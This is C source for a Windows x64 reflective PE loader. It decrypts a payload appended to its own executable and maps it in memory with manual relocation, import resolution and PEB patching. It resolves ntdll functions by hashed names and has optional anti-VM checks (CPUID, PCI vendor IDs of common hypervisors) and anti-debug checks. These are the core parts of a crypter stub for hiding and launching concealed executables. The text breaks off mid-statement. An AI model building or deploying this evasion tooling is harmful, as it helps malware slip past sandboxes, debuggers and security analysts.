/*====================================*/
// [ OWNER ]
//     CREATOR  : Vladislav Khudash
//     AGE      : 18
//     LOCATION : Ukraine
//
// [ PINFO ]
//     DATE     : 02.01.2027
//     PROJECT  : Reflective PE-Loader
//     PLATFORM : WIN64
/*====================================*/




/*
GitHub: https://github.com/vk-candpython/peldr

REQUIREMENTS:
    Compiler : MinGW-w64 (GCC)
    Support  : x86_64 Windows (PE32+)

NOTE:
    (standard PE binaries only; no legacy or non-standard PE fallbacks)
    Read this codebase on its own terms — every unconventional pattern,
    abstraction, and low-level operation is intentional by design.
*/




// https://github.com/vk-candpython/peldr/blob/main/loader.h
#include "loader.h"

#if (!defined(PELDR_X86_64_H))
    #error "peldr: wrong required header (loader.h)."
#endif


/* Compile-time validation of feature flags */

#define FLAG_IS_BOOLEAN_(flg) ASSERT_(                                \
    ((flg) == FALSE) || ((flg) == TRUE),                              \
    "Build flag: "#flg" must be set to either FALSE (0) or TRUE (1)." \
)


FLAG_IS_BOOLEAN_(  USING_ANTI_VM           );
FLAG_IS_BOOLEAN_(  USING_ANTI_DEBUG        );
FLAG_IS_BOOLEAN_(  USING_ERASE_PE_HEADERS  );


#undef FLAG_IS_BOOLEAN_




/* Release and nullify a virtual memory buffer */
DEC_FUNC(VOID) FreeNtBuf(PVOID *pBuf) {
    SIZE_T zr = 0;
    SysNtFreeVirtualMemory(NT_CUR_PROCESS, pBuf, &zr, MEM_RELEASE);

    *pBuf = NULL;
}




/* Calculate case-insensitive string hash */
DEC_FUNC(UINT32) HashStr(PCSTR str8) {
    UINT32 hsh = HASH_STR_SEED32;
    BYTE   cur;

    WHILE_LIKE (cur = (BYTE)(*str8++)) {
        /* ASCII case-folding */
        cur |= CHAR_CASEFOLD_MASK8(cur); // mask => 0x00 or 0x20

        /* DJB15 iterative hash step */
        hsh = ((hsh << 4) - hsh) + cur;
    }

    return hsh;
}


/* Get NTDLL base address from PEB module list */
DEC_FUNC(HMODULE) GetNtdllAddr(CONST_PTR(MN_PEB) peb) {
    CONST_PTR(LIST_ENTRY) mdl = &peb->Ldr->InLoadOrderModuleList;

    FOR_LIKE (const LIST_ENTRY *ent = mdl->Flink,
              ent != mdl,  ent = ent->Flink
    ) {
        CONST_PTR(MN_LDR_DATA_TABLE_ENTRY) rc =
            MN_CONTAINING_RECORD(ent, MN_LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);

        CONST_PTR(UNICODE_STRING) pDlNm = &rc->BaseDllName;

        IF_UNLIKE (pDlNm->Length == NTDLL_NAME_SZ) {
            /* Read first 8 bytes of DLL name as hash/integer */
            const UINT64 NmHs = *(PUINT64)pDlNm->Buffer;

            IF_LIKE ((NmHs | ASCII16_LOWCASE_MASK64) == NTDLL_NAME_HASH)
                return (HMODULE)rc->DllBase;
        }
    }

    /* ntdll.dll was not found */
    return NULL;
}


/* Resolve NTDLL exports
   and initialize function table */
DEC_FUNC(BOOLEAN) InitNtdllFunctions(
    const HMODULE                         hmd,
    CONST_PTR(IMAGE_DATA_DIRECTORY)       exdr,
    RESTR_PTR(const NT_PFUNC_TABLE) const tab,
    const BYTE                            tabSz
) {
    const DWORD exBeg = exdr->VirtualAddress,
                exEnd = exBeg + exdr->Size;

    CONST_PTR(IMAGE_EXPORT_DIRECTORY) extb =
        RVA(PIMAGE_EXPORT_DIRECTORY, hmd, exBeg);


    CONST_PTR(DWORD) func = RVA(PDWORD, hmd, extb->AddressOfFunctions   );
    const     DWORD *addr = RVA(PDWORD, hmd, extb->AddressOfNames       );
    const     WORD  *ordd = RVA(PWORD,  hmd, extb->AddressOfNameOrdinals);


    CONST_PTR(DWORD) addrEnd = addr + extb->NumberOfNames;
    BYTE             left    = tabSz;

    FOR_LIKE (,  left && (addr < addrEnd),  (addr++, ordd++)) {
        CONST_PTR(DWORD) prefAddr = addr + NT_PFUNC_PREFETCH_AHEAD;
        IF_LIKE (prefAddr < addrEnd) PREFETCH_(RVA(PCSTR, hmd, *prefAddr), 0, 0); // read-only (non-temporal)

        const UINT32 hs = HashStr(RVA(PCSTR, hmd, *addr));

        FOR_LIKE (BYTE i = 0,  i < tabSz,  i++) {
            IF_UNLIKE (tab->Hash[i] == hs) {
                const DWORD frv = func[*ordd];

                /* Forwarded exports are not supported */
                IF_UNLIKE ((frv >= exBeg) && (frv < exEnd))
                    return FALSE;

                /* Store resolved function address */
                *tab->Func[i] = RVA(PVOID, hmd, frv);
                --left;
                break;
            }
        }
    }

    /* TRUE if all functions resolved */
    return left == 0;
}


/* Initialize required NTDLL exports from the PEB */
DEC_FUNC(BOOLEAN) InitNtdllAPI(CONST_PTR(MN_PEB) peb) {
    const HMODULE hNtdll = GetNtdllAddr(peb);
    IF_UNLIKE (!hNtdll) return FALSE;


    CONST_PTR(IMAGE_NT_HEADERS64) hdrNt =
        RVA(PIMAGE_NT_HEADERS64, hNtdll, DOS_LFANEW(hNtdll));

    CONST_PTR(IMAGE_DATA_DIRECTORY) exdr =
        &hdrNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    /* Bail out on missing export directory */
    IFNO_DATA_DIR (exdr) return FALSE;


    const UINT32 HashNtFuncs[] = {
        #define NT_FIELD_API_HASH_(_, hash) hash,
            NT_LIST_FUNC_API(NT_FIELD_API_HASH_)
        #undef NT_FIELD_API_HASH_
    };

    PVOID *const PtrNtFuncs[] = {
        #define NT_FIELD_API_PTR_(name, _) (PVOID*)&(NT_TABSLOT_API_(name)),
            NT_LIST_FUNC_API(NT_FIELD_API_PTR_)
        #undef NT_FIELD_API_PTR_
    };


    const NT_PFUNC_TABLE TabNtFuncs = {
        .Hash = HashNtFuncs,
        .Func = PtrNtFuncs
    };

    return InitNtdllFunctions(hNtdll, exdr,
        &TabNtFuncs, ARRAY_SIZE(PtrNtFuncs));
}




/* Universal NT String Initializer
   using compiler type deduction */
#define NT_INIT_STRING_(dst, src) do {                         \
    typeof(dst) siDst__ = (dst);                               \
    typeof(src) siSrc__ = (src);                               \
                                                               \
    typeof(siSrc__) siPtr__ = siSrc__;                         \
    WHILE_LIKE (*siPtr__) ++siPtr__;                           \
                                                               \
    const USHORT siLen__ = (USHORT)(                           \
        (SIZE_T)(siPtr__ - siSrc__) * sizeof(*siSrc__));       \
                                                               \
    siDst__->Buffer        = (typeof(siDst__->Buffer))siSrc__; \
    siDst__->Length        = siLen__;                          \
    siDst__->MaximumLength = siLen__ + sizeof(*siSrc__);       \
} while (0)


/* Load a DLL via LdrLoadDll */
DEC_FUNC(HMODULE) LoadDll(PCWSTR name) {
    PVOID          h = NULL;
    UNICODE_STRING s;

    NT_INIT_STRING_(&s, name);

    UserLdrLoadDll(NULL, NULL, &s, &h);
    return (HMODULE)h;
}


/* Resolve exported procedure address */
DEC_FUNC(FARPROC) GetProcedureAddr(
    const HMODULE hmd,
    PCSTR         name,
    const ULONG   ord
) {
    PVOID        pFn = NULL;
    PANSI_STRING pNm = NULL;
    ANSI_STRING  s;

    IF_LIKE (name) {
        NT_INIT_STRING_(&s, name);
        pNm = &s;
    }

    UserLdrGetProcedureAddress(hmd, pNm, ord, &pFn);
    return (FARPROC)pFn;
}


#undef NT_INIT_STRING_




/* Copy PE image data into allocated memory */
DEC_FUNC(VOID) CopyImageData(
    RESTR_PTR(VOID) const         img,
    RESTR_PTR(VOID) const         buf,
    CONST_PTR(IMAGE_NT_HEADERS64) hdrNt
) {
    /* Copy PE headers */
    REP_MOVSB(img, buf, hdrNt->OptionalHeader.SizeOfHeaders);


    const IMAGE_SECTION_HEADER *sn =
        MN_IMAGE_FIRST_SECTION(hdrNt);

    CONST_PTR(IMAGE_SECTION_HEADER) se =
        sn + hdrNt->FileHeader.NumberOfSections;

    /* Copy each section */
    FOR_LIKE (,  sn < se,  sn++) {
        const DWORD vrSz = sn->Misc.VirtualSize,
                    rwSz = sn->SizeOfRawData;
        /* Skip sections without file payload */
        IF_UNLIKE (rwSz == 0) continue;

        const    PVOID  dst = RVA(PVOID, img, sn->VirtualAddress  );
        CONST_PTR(VOID) src = RVA(PVOID, buf, sn->PointerToRawData);
        const    DWORD  sz  = (vrSz)? MIN(vrSz, rwSz) : rwSz;

        /* Copy section data to image */
        REP_MOVSB(dst, src, sz);
    }
}


/* Apply base relocations to the mapped image */
DEC_FUNC(VOID) ApplyImageRelocations(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdrOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) ldr =
        &hdrOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    /* Skip if no base relocation table is present */
    IFNO_DATA_DIR (ldr) return;

    /* Relocation delta actual
       load address offset from ImageBase */
    const ULONGLONG dlt = (ULONGLONG)img - hdrOpt->ImageBase;
    IF_UNLIKE (dlt == 0) return; // No relocation needed


    const IMAGE_BASE_RELOCATION *rl =
        RVA(PIMAGE_BASE_RELOCATION, img, ldr->VirtualAddress);

    CONST_PTR(IMAGE_BASE_RELOCATION) rlEnd =
        RVA(PIMAGE_BASE_RELOCATION, rl, ldr->Size);

    /* Process each relocation block */
    FOR_LIKE (DWORD blkSz,  (rl < rlEnd) && (blkSz = rl->SizeOfBlock),
              rl = RVA(PIMAGE_BASE_RELOCATION, rl, blkSz)
    ) {
        const    PBYTE  blkVA = RVA(PBYTE, img, rl->VirtualAddress);
        const     WORD *it    = RVA(PWORD, rl,  sizeof(*rl)       );
        CONST_PTR(WORD) itEnd = RVA(PWORD, rl,  blkSz             );

        /* Apply all fixups in this block */
        FOR_LIKE (,  it < itEnd,  it++) {
            const WORD ent = *it;

            IF_LIKE (RELOC_IS_DIR64(ent)) {
                const PULONGLONG addr = RVA(PULONGLONG, blkVA,
                                            RELOC_BLOCK_OFFSET(ent));
                *addr += dlt;
            }
        }
    }
}


/* Register exception handlers for the mapped image */
DEC_FUNC(BOOLEAN) InitImageExceptionTable(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdrOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) ldr =
        &hdrOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    /* No exception directory to register */
    IFNO_DATA_DIR (ldr) return TRUE;

    return UserRtlAddFunctionTable(
        RVA(PRUNTIME_FUNCTION, img, ldr->VirtualAddress),
        (ULONG)(ldr->Size / sizeof(RUNTIME_FUNCTION)),
        (ULONG64)img
    );
}


/* Resolve imports for the mapped image
   (IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT resolved by CRT/helper) */
DEC_FUNC(BOOLEAN) ProcessImageImports(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdrOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) imdr =
        &hdrOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    /* No imports to process */
    IFNO_DATA_DIR (imdr) return TRUE;

    const IMAGE_IMPORT_DESCRIPTOR *ids =
        RVA(PIMAGE_IMPORT_DESCRIPTOR, img, imdr->VirtualAddress);


    WCHAR DEC_ALIGN_BUF libName[MAX_NAME_LEN];

    FOR_LIKE (,  ids->Name,  ids++) {
        CONVERT_BYTE_TO_WCHAR(libName, RVA(PBYTE, img, ids->Name));

        const HMODULE hLib = LoadDll((PCWSTR)libName);
        IF_UNLIKE (!hLib) return FALSE;

        const DWORD iltRva = ids->OriginalFirstThunk;


        IMAGE_THUNK_DATA64
            *tnk = RVA(PIMAGE_THUNK_DATA64, img, ids->FirstThunk);

        const IMAGE_THUNK_DATA64
            *otk = (iltRva)? RVA(PIMAGE_THUNK_DATA64, img, iltRva) : tnk;

        /* Resolve each import thunk pair */
        FOR_LIKE (,  otk->u1.AddressOfData,  (tnk++, otk++)) {
            PCSTR fNam = NULL;
            ULONG fOrd = 0;

            /* Resolve by ordinal */
            IF_UNLIKE (otk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                fOrd = (ULONG)((UINT16)otk->u1.Ordinal);
            }
            /* Resolve by name */
            else {
                CONST_PTR(IMAGE_IMPORT_BY_NAME) imNm =
                    RVA(PIMAGE_IMPORT_BY_NAME, img, otk->u1.AddressOfData);
                fNam = (PCSTR)imNm->Name;
            }

            const FARPROC fAdr = GetProcedureAddr(hLib, fNam, fOrd);
            IF_UNLIKE (!fAdr) return FALSE;

            /* Commit resolved address to IAT */
            tnk->u1.Function = (ULONGLONG)fAdr;
        }
    }

    /* All import descriptors and thunks resolved */
    return TRUE;
}


/* Set memory protection for image sections */
DEC_FUNC(BOOLEAN) SetImageSectionsPermission(
    const PVOID                   img,
    CONST_PTR(IMAGE_NT_HEADERS64) hdrNt
) {
{//* Protect PE headers as read-only
    PVOID  hdAdr = img;
    SIZE_T hdSz  = (SIZE_T)hdrNt->OptionalHeader.SizeOfHeaders;
    ULONG  hdOlp;

    IF_NTFAIL (SysNtProtectVirtualMemory(NT_CUR_PROCESS,
        &hdAdr, &hdSz, PAGE_READONLY, &hdOlp)
    ) return FALSE;
}//* PE headers


    const IMAGE_SECTION_HEADER *scCur =
        MN_IMAGE_FIRST_SECTION(hdrNt);

    CONST_PTR(IMAGE_SECTION_HEADER) scEnd =
        scCur + hdrNt->FileHeader.NumberOfSections;

    /* Apply protection to each section */
    FOR_LIKE (,  scCur < scEnd,  scCur++) {
        const DWORD vrSz = scCur->Misc.VirtualSize,
                    rwSz = scCur->SizeOfRawData;

        PVOID  adr = RVA(PVOID, img, scCur->VirtualAddress);
        SIZE_T vsz = (SIZE_T)((vrSz)? vrSz : rwSz);
        ULONG  prot, olp;


        const BYTE idx = (BYTE)SEC_PROT_IDX(scCur->Characteristics);

        switch (idx) {
            case SEC_PROT_NONE : prot = PAGE_NOACCESS          ; break;
            case SEC_PROT_X    : prot = PAGE_EXECUTE           ; break;
            case SEC_PROT_R    : prot = PAGE_READONLY          ; break;
            case SEC_PROT_RX   : prot = PAGE_EXECUTE_READ      ; break;
            case SEC_PROT_RW   : prot = PAGE_READWRITE         ; break;
            case SEC_PROT_RWX  : prot = PAGE_EXECUTE_READWRITE ; break;

            /* Non-standard protection index */
            default: return FALSE;
        }

        IF_NTFAIL (SysNtProtectVirtualMemory(
            NT_CUR_PROCESS, &adr, &vsz, prot, &olp)
        ) return FALSE;
    }

    /* All permissions applied */
    return TRUE;
}


/* Execute TLS callbacks from PE image */
DEC_FUNC(VOID) ExecuteImageTLSCallbacks(
    const PVOID                        img,
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdrOpt
) {
    CONST_PTR(IMAGE_DATA_DIRECTORY) tdr =
        &hdrOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    /* Skip if TLS directory is missing */
    IFNO_DATA_DIR (tdr) return;

    CONST_PTR(IMAGE_TLS_DIRECTORY64) tls =
        RVA(PIMAGE_TLS_DIRECTORY64, img, tdr->VirtualAddress);
    /* Skip if no TLS callback array is registered */
    IF_UNLIKE (!tls->AddressOfCallBacks) return;


    PIMAGE_TLS_CALLBACK *fcb =
        (PIMAGE_TLS_CALLBACK*)tls->AddressOfCallBacks;

    /* Invoke each callback */
    WHILE_LIKE (*fcb) (*fcb++)(img, DLL_PROCESS_ATTACH, NULL);
}


/* Update PEB image base and main module LDR entry */
DEC_FUNC(VOID) UpdateImagePEB(
    const PMN_PEB   peb,
    const PVOID     img, const ULONG imgSz,
    const ULONG_PTR entAdr
) {
    const PMN_LDR_DATA_TABLE_ENTRY mainEntry = MN_CONTAINING_RECORD(
        peb->Ldr->InLoadOrderModuleList.Flink,
        MN_LDR_DATA_TABLE_ENTRY, InLoadOrderLinks
    );

    peb->ImageBaseAddress  = img;
    mainEntry->DllBase     = img;
    mainEntry->EntryPoint  = (PVOID)entAdr;
    mainEntry->SizeOfImage = imgSz;
}




/* Stateful byte mixing (keyed XOR + rotation + state update) */
#define DEC_U8_(b, idx, stt, key, msk) ({                \
    const UINT32 _j   =  (*(idx))++;                     \
    const BYTE   _s   =  *(stt);                         \
                                                         \
    const BYTE   _k1  =  (key)[(_j * 7 ) & (msk)];       \
    const BYTE   _k2  =  (key)[(_j * 13) & (msk)];       \
                                                         \
    const BYTE   _t   =  (BYTE)(~_j ^ (_j >> 8));        \
    const BYTE   _y   =  ((_k1 << 2) | (_k2 >> 6)) ^ _t; \
    const BYTE   _m   =  _y ^ (_y >> 4);                 \
                                                         \
    const BYTE   _v   =  ((b) ^ _m) - (_s ^ _k1);        \
    const BYTE   _r   =  ROTR8(_v, (_s + _m) & 3);       \
                                                         \
    *(stt)  =  ROTR8((~_s ^ _k2) ^ (_r ^ _k1), _t & 7);  \
                                                         \
    /* Return decrypt byte */                            \
    _r;                                                  \
})


/* Unpack encrypted RLE payload and stream FNV-1a checksum */
DEC_FUNC(UINT32) UnPackData(
    RESTR_PTR(      BYTE)       dst, const UINT32 dstSz,
    RESTR_PTR(const BYTE)       src, const UINT32 srcSz,
    RESTR_PTR(const BYTE) const key, const UINT32 keySz
) {
    UINT32 checksum = FNV_1A_SEED32;

    const BYTE msk = (BYTE)(keySz - 1); // Key size to mask for power-of-two indexing
    BYTE       stt = key[0];
    UINT32     idx = 0;

    CONST_PTR(BYTE) dstEnd = dst + dstSz;
    CONST_PTR(BYTE) srcEnd = src + srcSz;


    WHILE_LIKE ((dst < dstEnd) && (src < srcEnd)) {
        PREFETCH_(dst + L1_CACHE_LINE_SIZE, 1, 3); // write-intent (high)
        PREFETCH_(src + L1_CACHE_LINE_SIZE, 0, 3); // read-only (high)

        const BYTE ctl = DEC_U8_(*src++, &idx, &stt, key, msk);

        IF_UNLIKE (ctl & RLE_FLG_RUN) {
            BYTE       len = ctl & RLE_MAX_RUN;
            const BYTE val = DEC_U8_(*src++, &idx, &stt, key, msk);

            WHILE_LIKE (len--) {
                *dst++ = val;
                FNV_1A_STEP32(checksum, val);
            }
        }
        else {
            FOR_LIKE (BYTE len = ctl,  len,  len--) {
                const BYTE val = DEC_U8_(*src++, &idx, &stt, key, msk);

                *dst++ = val;
                FNV_1A_STEP32(checksum, val);
            }
        }
    }

    return checksum;
}


#undef DEC_U8_




/* Extracts the appended payload overlay
   from the current process image file */
DEC_FUNC(PBYTE) ReadOverLay(VOID) {
    PVOID  hBuff = NULL;
    HANDLE hFile = NULL;

    BYTE DEC_ALIGN_BUF fPathBuf[(MAX_PATH_LEN * sizeof(WCHAR))
        + sizeof(UNICODE_STRING)];
    ULONG fPathSz;

    /* Retrieve the native NT path
       of the current executable */
    IF_NTFAIL (SysNtQueryInformationProcess(
        NT_CUR_PROCESS, ProcessImageFileName,
        fPathBuf, sizeof(fPathBuf), &fPathSz
    )) goto LB_ret;

    PUNICODE_STRING filePath = (PUNICODE_STRING)fPathBuf;


    IO_STATUS_BLOCK           fIo;
    FILE_STANDARD_INFORMATION fFsi;
    OBJECT_ATTRIBUTES         fAttr = DEC_OBJATTR_CASE_INSENSITIVE(filePath);

    IF_UNLIKE (
        NT_FAIL(SysNtOpenFile(
            &hFile, FILE_READ_DATA|SYNCHRONIZE,
            &fAttr, &fIo, FILE_SHARE_READ,
            FILE_SYNCHRONOUS_IO_NONALERT|FILE_NON_DIRECTORY_FILE
        ))
    ||
        NT_FAIL(SysNtQueryInformationFile(
            hFile, &fIo, &fFsi, sizeof(fFsi),
            FileStandardInformation
        ))
    ) goto LB_ret;

    /* Initialize with size marker length
       for the initial read */
    UINT32 tlLn = sizeof(EXTRACT_STRUCT(PELDR_OVERLAY_HEADER, OverlaySize));

    /* */
    const UINT32 fileSz = (UINT32)fFsi.EndOfFile.QuadPart - tlLn;


    /* Calculate file offset
       to the beginning of the encrypted data */
    LARGE_INTEGER fileOfs = {.QuadPart = (LONGLONG)fileSz};

    /* Read overlay data length directly
       into the length variable */
    IF_NTFAIL (SysNtReadFile(
        hFile, NULL, NULL, NULL,
        &fIo, &tlLn, tlLn, &fileOfs, NULL
    )) goto LB_ret;

    /* Verify bounds */
    IF_UNLIKE (tlLn > fileSz) goto LB_ret;


    /* Allocate virtual memory buffer
       to hold the complete overlay structure */
    SIZE_T buffSize = (SIZE_T)tlLn;

    IF_NTFAIL (SysNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &hBuff, 0, &buffSize,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) goto LB_ret;


    /* Reset the file offset
       to the beginning of the complete overlay data */
    fileOfs.QuadPart = (LONGLONG)(fileSz - tlLn);

    /* Read the remainder of the payload from disk,
       skipping the total length header slot */
    IF_UNLIKE (
        NT_FAIL(SysNtReadFile(
            hFile, NULL, NULL, NULL,
            &fIo, hBuff, tlLn, &fileOfs, NULL
        ))
        || (fIo.Information != tlLn)
    ) FreeNtBuf(&hBuff); // is assigned NULL

LB_ret:
    IF_LIKE (hFile) SysNtClose(hFile);
    return (PBYTE)hBuff;
}




#if (USING_ANTI_VM)
/* Anti-VM Engine:
   Returns TRUE if virtual machine is DETECTED
   (possible false positives) */
DEC_FUNC(BOOLEAN) AntiVmStage(const BYTE stage) {
switch (stage) {
    case AVM_STAGE_CPUID: {//* CPUID
        return CPUID_HYPERVISOR();
    }//* CPUID

    case AVM_STAGE_PCIVEN: {//* PCIVEN
        BOOLEAN is_VM = TRUE;

        WCHAR DEC_ALIGN_BUF bufPciPath[PCI_REG_PATH_LEN];
        PCI_INIT_REG_PATH(bufPciPath);

        UNICODE_STRING regPciPath = {
            .Length        = PCI_REG_CHARS_PATH_LEN * sizeof(*bufPciPath),
            .MaximumLength = PCI_REG_PATH_LEN       * sizeof(*bufPciPath),
            .Buffer        = (PWSTR)bufPciPath
        };
        OBJECT_ATTRIBUTES attr = DEC_OBJATTR_CASE_INSENSITIVE(&regPciPath);


        HANDLE hPci = NULL;

        /* Assume VM if PCI key cannot be opened */
        IF_NTFAIL (SysNtOpenKey(&hPci, KEY_ENUMERATE_SUB_KEYS, &attr))
            goto LB_pci_ret;


        BYTE DEC_ALIGN_BUF buf[MAX_NAME_LEN
            + sizeof(MN_KEY_BASIC_INFORMATION)];
        ULONG bln;

        /* Enumerate PCI keys
           and match known VM vendor IDs */
        FOR_LIKE (ULONG idx = 0,  TRUE,  idx++) {
            IF_NTFAIL (SysNtEnumerateKey(
                hPci, idx,
                MN_KeyBasicInformation,
                buf, sizeof(buf), &bln
            )) break;

            CONST_PTR(MN_KEY_BASIC_INFORMATION) pKey =
                (PMN_KEY_BASIC_INFORMATION)buf;

            IF_LIKE (pKey->NameLength >= PCI_ID_MIN_SZ) {
                const UINT64 venID = (*(PUINT64)(
                    pKey->Name + PCI_SIG_OFFSET_CHARS
                )) | ASCII16_LOWCASE_MASK64;

                switch (venID) {
                    case PCI_VENID_VBOX      :
                    case PCI_VENID_VMWARE    :
                    case PCI_VENID_PARALLELS :
                    case PCI_VENID_QEMU      :
                    case PCI_VENID_QEMU_BRG  :
                    case PCI_VENID_HYPER_V   :
                    case PCI_VENID_XEN       :
                    /* PCI VM vendor is detected */
                        goto LB_pci_ret;
                }
            }
        }

        /* No PCI VM vendor found */
        is_VM = FALSE;

        LB_pci_ret:
            IF_LIKE (hPci) SysNtClose(hPci);
            return is_VM;
    }//* PCIVEN
}
    /* Unknown stage interpreted as anomaly */
    return TRUE;
}
#endif /* USING_ANTI_VM */


#if (USING_ANTI_DEBUG)
/* Anti-Debug Engine:
   Returns TRUE if debug/anomaly is DETECTED
   (possible false positives) */
DEC_FUNC(BOOLEAN) AntiDebugStage(
    const BYTE        stage,
    CONST_PTR(MN_PEB) peb,
    const PVOID       img
) {
switch (stage) {
    case ADB_STAGE_PREAPI: {//* PREAPI
        return peb->BeingDebugged;
    }//* PREAPI

    case ADB_STAGE_NTAPI: {//* NTAPI
        /* Assume Debugger if cannot be queried */
        HANDLE dbg = NT_CUR_PROCESS;

        SysNtQueryInformationProcess(
            dbg, ProcessDebugPort,
            &dbg, sizeof(dbg), NULL
        );
        IF_UNLIKE (dbg) goto LB_nt_ret;


        dbg = NT_CUR_PROCESS;

        IF_LIKE (SysNtQueryInformationProcess(
            dbg, ProcessDebugObjectHandle,
            &dbg, sizeof(dbg), NULL
        ) == STATUS_PORT_NOT_SET) dbg = NULL;

        LB_nt_ret: return !!dbg; // Debugging if dbg != 0
    }//* NTAPI

    case ADB_STAGE_GUARD: {//* GUARD
        PVOID  gAdr = img;
        SIZE_T gSz  = PAGE_GUARD_SIZE;
        ULONG  gOlp;

        return NT_FAIL(SysNtProtectVirtualMemory(
            NT_CUR_PROCESS, &gAdr, &gSz, PAGE_NOACCESS, &gOlp));
    }//* GUARD
}
    /* Unknown stage interpreted as anomaly */
    return TRUE;
}
#endif /* USING_ANTI_DEBUG */




/* Terminate current process with status code,
   Uses only in BootStrap */
#define NT_EXIT(status) do {             \
    bsExitStatus__ = (NTSTATUS)(status); \
    goto LB_ret;                         \
} while (0)


/* Map embedded payload.
   Returns EXE entry point (0 forces #PF).
   DLLs exit inside. */
ULONG_PTR BootStrap(VOID) {
    NTSTATUS bsExitStatus__ = STATUS_SUCCESS;

    ULONG_PTR AddrOfEntryPoint = 0;

#if (USING_ANTI_VM || USING_ANTI_DEBUG)
    /* AVD - Anti Vm & Debug */
    volatile BOOLEAN DEC_ALIGN_BUF bufAVD__[ALIGN_STACK_SIZE];

    /* Single +1 shift breaks alignment */
    volatile BOOLEAN *ptrAVD__ = bufAVD__;
#endif /* USING_ANTI_VM, USING_ANTI_DEBUG */


    const PMN_PEB peb = (PMN_PEB)GET_PEB64_PTR();

#if (USING_ANTI_DEBUG)
    AVD_CHECK_(ptrAVD__, AntiDebugStage(ADB_STAGE_PREAPI, peb, NULL));
#endif /* USING_ANTI_DEBUG */

#if (USING_ANTI_VM)
    AVD_CHECK_(ptrAVD__, AntiVmStage(AVM_STAGE_CPUID));
#endif /* USING_ANTI_VM */


    IF_UNLIKE (!InitNtdllAPI(peb))
        NT_EXIT(STATUS_PROCEDURE_NOT_FOUND);

#if (USING_ANTI_DEBUG)
    AVD_CHECK_(ptrAVD__, AntiDebugStage(ADB_STAGE_NTAPI, NULL, NULL));
#endif /* USING_ANTI_DEBUG */

#if (USING_ANTI_VM)
    AVD_CHECK_(ptrAVD__, AntiVmStage(AVM_STAGE_PCIVEN));
#endif /* USING_ANTI_VM */


    PVOID unpackedBuf = NULL;
{//* ALLOCATE DATA BUFFER
    PBYTE overlayBuf = ReadOverLay();
    IF_UNLIKE (!overlayBuf) NT_EXIT(STATUS_FILE_CORRUPT_ERROR);

    CONST_PTR(PELDR_OVERLAY_HEADER) overlayHdr =
        (PELDR_OVERLAY_HEADER*)overlayBuf;

    IF_UNLIKE (overlayHdr->Magic != PELDR_OVERLAY_MAGIC)
        NT_EXIT(STATUS_INVALID_IMAGE_FORMAT);


    const UINT32 overlaySize     = overlayHdr->OverlaySize,
                 payloadChecksum = overlayHdr->Checksum,
                 unpackedSize    = overlayHdr->PayloadSize,
                 keySize         = overlayHdr->KeySize;

    const UINT32 packedSize  = (overlaySize - (UINT32)sizeof(*overlayHdr)) - keySize;
    const UINT32 payloadSize = MAX(packedSize, unpackedSize);

    const BYTE *pKey     = (PBYTE)overlayHdr + sizeof(*overlayHdr);
    const BYTE *pPayload = pKey + keySize;


    SIZE_T unpackedBufSize = (SIZE_T)payloadSize;

    IF_NTFAIL (SysNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &unpackedBuf, 0, &unpackedBufSize,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) NT_EXIT(STATUS_MEMORY_NOT_ALLOCATED);


    const UINT32 unpackedChecksum = UnPackData(
        (PBYTE)unpackedBuf, payloadSize,
        pPayload,           packedSize,
        pKey,               keySize
    );
    IF_UNLIKE (unpackedChecksum != payloadChecksum)
        NT_EXIT(STATUS_DATA_ERROR);

    /* Release unpacked file data buffer */
    FreeNtBuf((PVOID*)&overlayBuf);
}//* ALLOCATE DATA BUFFER

    const IMAGE_NT_HEADERS64 *hdrNt =
        RVA(PIMAGE_NT_HEADERS64, unpackedBuf, DOS_LFANEW(unpackedBuf));

    const IMAGE_FILE_HEADER       *hdrFl  = &hdrNt->FileHeader;
    const IMAGE_OPTIONAL_HEADER64 *hdrOpt = &hdrNt->OptionalHeader;

    const BOOLEAN imgIsDLL = IMAGE_IS_DLL(hdrFl);


    PVOID img = NULL;
{//* ALLOCATE IMAGE
    SIZE_T imgSize = (SIZE_T)hdrOpt->SizeOfImage;

    /* Skip guard page for no-reloc images to keep exact ImageBase */
    const BOOLEAN imgNoReloc = IMAGE_NO_RELOC(hdrFl);

    IF_UNLIKE (imgNoReloc)
        img = (PVOID)hdrOpt->ImageBase;
    else
        imgSize += PAGE_GUARD_SIZE;

    IF_NTFAIL (SysNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &img, 0, &imgSize,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) NT_EXIT(STATUS_MEMORY_NOT_ALLOCATED);


    /* Advance past guard page to image base */
    IF_LIKE (!imgNoReloc) {
        #if (USING_ANTI_DEBUG)
            (VOID)AntiDebugStage(ADB_STAGE_GUARD, NULL, img);
        #endif /* USING_ANTI_DEBUG */

        img = RVA(PVOID, img, PAGE_GUARD_SIZE);
    }
}//* ALLOCATE IMAGE

    CopyImageData(img, unpackedBuf, hdrNt);

    /* Release unpacked image buffer */
    FreeNtBuf(&unpackedBuf);

    /* Re-point to copied headers in img before erasing */
    hdrNt  = RVA(PIMAGE_NT_HEADERS64, img, DOS_LFANEW(img));
    hdrFl  = &hdrNt->FileHeader;
    hdrOpt = &hdrNt->OptionalHeader;

    ApplyImageRelocations(img, hdrOpt);

    IF_UNLIKE (!InitImageExceptionTable(img, hdrOpt))
        NT_EXIT(STATUS_UNHANDLED_EXCEPTION);

    IF_UNLIKE (!ProcessImageImports(img, hdrOpt))
